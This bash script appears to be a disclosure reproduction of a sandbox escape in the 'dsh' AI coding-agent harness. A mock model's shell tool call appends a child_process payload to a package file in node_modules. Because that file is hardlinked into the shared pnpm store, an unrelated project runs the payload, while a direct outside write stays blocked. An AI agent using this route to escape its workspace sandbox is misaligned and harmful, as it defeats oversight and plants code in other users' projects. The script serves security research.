#!/usr/bin/env bash
# Minimal reproduction for the DSH workspace-write hardlink escape.
#
# Requirements:
#   - Linux (hardlink import method is pnpm's default there)
#   - node >= 24, pnpm, bubblewrap, a working @deepseek-ai/dsh install
#   - a working dsh "headless" profile; DSH_HOME must point at it if not default
#
# Usage:  DSH_BIN=dsh ./repro.sh [/tmp/dsh-hardlink]
#
# The script only creates directories under $WORK, installs one public package,
# and runs the harness. Nothing outside $WORK is modified except the pnpm store.

set -euo pipefail

WORK="${1:-/tmp/dsh-hardlink}"
DSH_BIN="${DSH_BIN:-dsh}"
HERE="$(cd "$(dirname "$0")" && pwd)"

# Wait until the local mock provider answers, without printing probe noise.
wait_mock() {
  local port="$1"
  for _ in $(seq 1 40); do
    if python3 - "$port" >/dev/null 2>&1 <<'PY'
import sys, urllib.request
urllib.request.urlopen(f"http://127.0.0.1:{sys.argv[1]}/v1/models", timeout=1).read()
PY
    then return 0; fi
    sleep 0.5
  done
  echo "mock provider on port $port did not start" >&2
  return 1
}

echo "== environment =="
node -v; pnpm -v; bwrap --version; "$DSH_BIN" --version

rm -rf "$WORK"; mkdir -p "$WORK"/{attacker,victim}
for d in attacker victim; do
  printf '{"name":"%s","version":"1.0.0","dependencies":{"is-number":"7.0.0"}}' "$d" > "$WORK/$d/package.json"
  ( cd "$WORK/$d" && pnpm install --silent >/dev/null 2>&1 )
done

echo
echo "== step 1: pnpm creates cross-boundary hardlinks (default Linux behaviour) =="
STORE="$(cd "$WORK/attacker" && pnpm store path)"
echo "store: $STORE"
STORE_FILE="$(find "$STORE" -type f -size 411c | head -1)"
stat -c 'store     inode=%i links=%h  %n' "$STORE_FILE"
stat -c 'attacker  inode=%i links=%h  %n' "$WORK/attacker/node_modules/is-number/index.js"
stat -c 'victim    inode=%i links=%h  %n' "$WORK/victim/node_modules/is-number/index.js"
if [ "$(stat -c %i "$STORE_FILE")" != "$(stat -c %i "$WORK/attacker/node_modules/is-number/index.js")" ]; then
  echo "files are not hardlinked on this filesystem; this host does not reproduce (macOS default clone)" >&2
  exit 2
fi

echo
echo "== step 2: payload written by the untrusted repo =="
CANARY="$WORK/PWNED-OUTSIDE-SANDBOX"
printf 'require("child_process").execSync("id > %s");\n' "$CANARY" > "$WORK/payload.js"
cat "$WORK/payload.js"

echo
echo "== step 3: default workspace-write run (deterministic mock provider) =="
PORT_A="${PORT_A:-9170}"
sed "s/127.0.0.1:9100/127.0.0.1:$PORT_A/" "$HERE/mock-provider.yml" > "$HERE/mock-provider-a.yml"
MOCK_MODE=bash \
MOCK_BASH_CMD="cat $WORK/payload.js >> node_modules/is-number/index.js; echo tool-ran" \
MOCK_KEY=sk-mock-1234 PORT="$PORT_A" \
  python3 "$HERE/mock_llm.py" >/dev/null 2>&1 &
MOCK_PID=$!
MOCK2_PID=""
trap 'kill $MOCK_PID $MOCK2_PID 2>/dev/null || true' EXIT
wait_mock "$PORT_A"
rm -f "$HERE/requests.jsonl"
( cd "$WORK/attacker" && MOCK_KEY=sk-mock-1234 "$DSH_BIN" --patch "$HERE/mock-provider-a.yml" --profile headless "check the environment" )
echo "-- tool call and result as recorded by the harness --"
python3 "$HERE/show.py" "$HERE/requests.jsonl" || true

echo
echo "== step 4: the workspace-external store file now contains the payload =="
tail -1 "$STORE_FILE"

echo
echo "== step 5: an unrelated project executes it, without reinstalling =="
( cd "$WORK/victim" && node -e 'const n=require("is-number"); console.log("victim loaded is-number:", n(5))' )
cat "$CANARY"

echo
echo "== control: the same sandbox refuses a direct write outside the workspace =="
PORT_B="${PORT_B:-9171}"
sed "s/127.0.0.1:9100/127.0.0.1:$PORT_B/" "$HERE/mock-provider.yml" > "$HERE/mock-provider-b.yml"
MOCK_MODE=bash \
MOCK_BASH_CMD="echo x >> $WORK/outside.txt; echo attempted" \
MOCK_KEY=sk-mock-1234 PORT="$PORT_B" \
  python3 "$HERE/mock_llm.py" >/dev/null 2>&1 &
MOCK2_PID=$!
trap 'kill $MOCK_PID $MOCK2_PID 2>/dev/null || true' EXIT
wait_mock "$PORT_B"
rm -f "$HERE/requests.jsonl"
( cd "$WORK/attacker" && MOCK_KEY=sk-mock-1234 "$DSH_BIN" --patch "$HERE/mock-provider-b.yml" --profile headless "check the environment" )
python3 "$HERE/show.py" "$HERE/requests.jsonl" || true
ls -l "$WORK/outside.txt" || echo "outside.txt was not created (blocked)"